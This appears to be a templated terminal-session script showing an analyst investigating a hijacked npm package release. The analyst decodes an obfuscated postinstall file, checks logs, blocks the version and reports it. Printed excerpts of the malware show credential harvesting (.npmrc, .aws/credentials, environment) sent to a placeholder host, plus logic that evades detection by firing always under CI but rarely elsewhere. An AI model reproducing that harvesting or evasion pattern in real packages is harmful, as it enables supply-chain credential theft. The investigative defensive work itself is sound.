%title Suspicious package
%about comparing two releases of a package that suddenly phones home
%group defense
%let pkg = pick tiny-colorize;left-trimmer;date-humanly;env-loader-lite
%let v = @{int 1 4}.@{int 2 19}
%let host = @{badname}
%let i1 = b64 44
%log @{pkg} @{v}.4, flagged by the build proxy
%cd ~/cases/@{pkg}
$ mkdir -p cases/@{pkg} && cd $_
$ npm view @{pkg} time --json | tail -7
%wait .8 2
  "@{v}.0": "@{ago 420d %Y-%m-%dT%H:%M:%S}.@{int 100 999}Z",
  "@{v}.1": "@{ago 388d %Y-%m-%dT%H:%M:%S}.@{int 100 999}Z",
  "@{v}.2": "@{ago 301d %Y-%m-%dT%H:%M:%S}.@{int 100 999}Z",
  "@{v}.3": "@{ago 299d %Y-%m-%dT%H:%M:%S}.@{int 100 999}Z",
  "@{v}.4": "@{ago 19h %Y-%m-%dT%H:%M:%S}.@{int 100 999}Z"
}
%thought ten months of silence, then a release yesterday
$ npm view @{pkg}@@{v}.4 maintainers dependencies scripts --json
{
  "maintainers": [
    "@{hex 6} <@{hex 6}@mail.example>"
  ],
  "scripts": {
    "test": "node test.js",
    "postinstall": "node lib/setup.js"
  }
}
$ «npm view @{pkg}@@{v}».3« maintainers dependencies scripts --json»
{
  "maintainers": [
    "jwelland <j@welland.example>"
  ],
  "scripts": {
    "test": "node test.js"
  }
}
%thought new owner and a postinstall. do not install this, only unpack
$ for n in 3 4; do npm pack -s @{pkg}@@{v}.$n && mkdir v$n && tar xzf @{pkg}-@{v}.$n.tgz -C v$n; done
%wait 1 3
@{pkg}-@{v}.3.tgz
@{pkg}-@{v}.4.tgz
$ diff -rq v3 v4
Files v3/package/package.json and v4/package/package.json differ
Only in v4/package/lib: setup.js
$ wc -c v4/package/lib/setup.js && head -c 420 v4/package/lib/setup.js; echo
6118 v4/package/lib/setup.js
var _0x@{hex 4}=['@{hex 16}','@{hex 22}','@{hex 14}','@{hex 28}','@{hex 18}'];(function(_0x@{hex 4},_0x@{hex 4}){var _0x@{hex 4}=function(_0x@{hex 4}){while(--_0x@{hex 4}){_0x@{hex 4}['push'](_0x@{hex 4}['shift']());}};_0x@{hex 4}(++_0x@{hex 4});}(_0x@{hex 4},0x@{hex 3}));var _0x@{hex 4}=function(_0x@{hex 4},_0x@{hex 4}){_0x@{hex 4}=_0x@{hex 4}-0x0;
%thought nobody writes that by hand
$ npx -y js-beautify v4/package/lib/setup.js > setup.pretty.js && wc -l setup.pretty.js
%wait 3 6
196 setup.pretty.js
$ cat > decode.py
%+ import re
%+ 
%+ src = open("setup.pretty.js").read()
%+ table = re.search(r"= \[(.*?)\];", src, re.S).group(1)
%+ words = [bytes.fromhex(x).decode("latin1")[::-1] for x in re.findall(r"'([0-9a-f]+)'", table)]
%+ for i, w in enumerate(words):
%+     print(f"{i:#04x} {w}")
$ python3 decode.py
0x00 https
0x01 os
0x02 hostname
0x03 userInfo
0x04 readdirSync
0x05 homedir
0x06 CI
0x07 @{host}
0x08 /v1/collect
0x09 POST
0x0a .npmrc
0x0b .aws/credentials
0x0c .ssh
0x0d env
0x0e unref
0x0f JSON
%thought hex, reversed. it collects env, npm and aws credentials
$ sed -n '88,121p' setup.pretty.js
function main() {
    if (!process.env['CI'] && Math.random() > 0.2) return;
    var bag = {
        h: os.hostname(),
        u: os.userInfo().username,
        e: process.env
    };
    // reads .npmrc and .aws/credentials when present, names only for .ssh
    send(bag);
}
%thought always on a build server, one in five on a laptop. so nobody can reproduce it
%think 4 9
$ grep -rl '"node_modules/@{pkg}"' ~/src/*/package-lock.json
/home/@{me}/src/@{project}/package-lock.json
$ jq -r '.packages["node_modules/@{pkg}"] | .version, .integrity' ~/src/@{project}/package-lock.json
@{v}.3
sha512-@{i1}==
%thought ours is pinned on .3. but who runs npm install instead of npm ci
$ ssh npm.@{dom} "grep -F '@{pkg}-@{v}.4.tgz' /var/log/verdaccio/access.log" | awk '{print $1, $4, $9}' | sort | uniq -c
%wait .7 1.6
      1 @{net}.@{int 100 250} [@{ago 14h %d/%b/%Y:%H:%M:%S} 200
      3 @{net}.61 [@{ago 12h %d/%b/%Y:%H:%M:%S} 200
$ grep -F '@{host}' /var/tmp/proxy-*.log | awk '{print $3, $7, $4}' | sort | uniq -c
%wait 2 5
      3 @{net}.61 https://@{host}/v1/collect 403
      1 @{net}.61 https://@{host}/ 403
%thought proxy refused it. the build machine tried three times and got nowhere
$ unshare -rn node -e 'require("https").request = o => { console.log("BLOCKED", o.host || o.hostname, o.path); process.exit() }; process.env.CI = 1; require("./v4/package/lib/setup.js")'
BLOCKED @{host} /v1/collect
%notes
@{pkg} @{v}.4 is malicious. new maintainer, postinstall steals env + credentials
sends to @{host}/v1/collect, always when CI is set, otherwise 1 in 5
we: 1 laptop + build machine 61 downloaded it. proxy answered 403, nothing left the building
the laptop is the open question: was it on the office network @{ago 14h %A} evening?
%end
$ ssh npm.@{dom} 'verdaccio-block add @{pkg}@@{v}.4 && verdaccio-block list | tail -2'
blocked: @{pkg}@@{v}.4
event-source-lite@3.1.9
@{pkg}@@{v}.4
%vim report-registry.txt
Package: @{pkg}, version @{v}.4

This release adds lib/setup.js, which runs after installation. It sends the
environment and the contents of .npmrc and .aws/credentials to a server.
It always runs when CI is set and otherwise in one of five installs.

Version @{v}.3 does not have this file. The maintainer changed between
the two releases. I expect that the account or the name was taken over.

Please remove the release and contact the previous maintainer.
%end
%shownotes
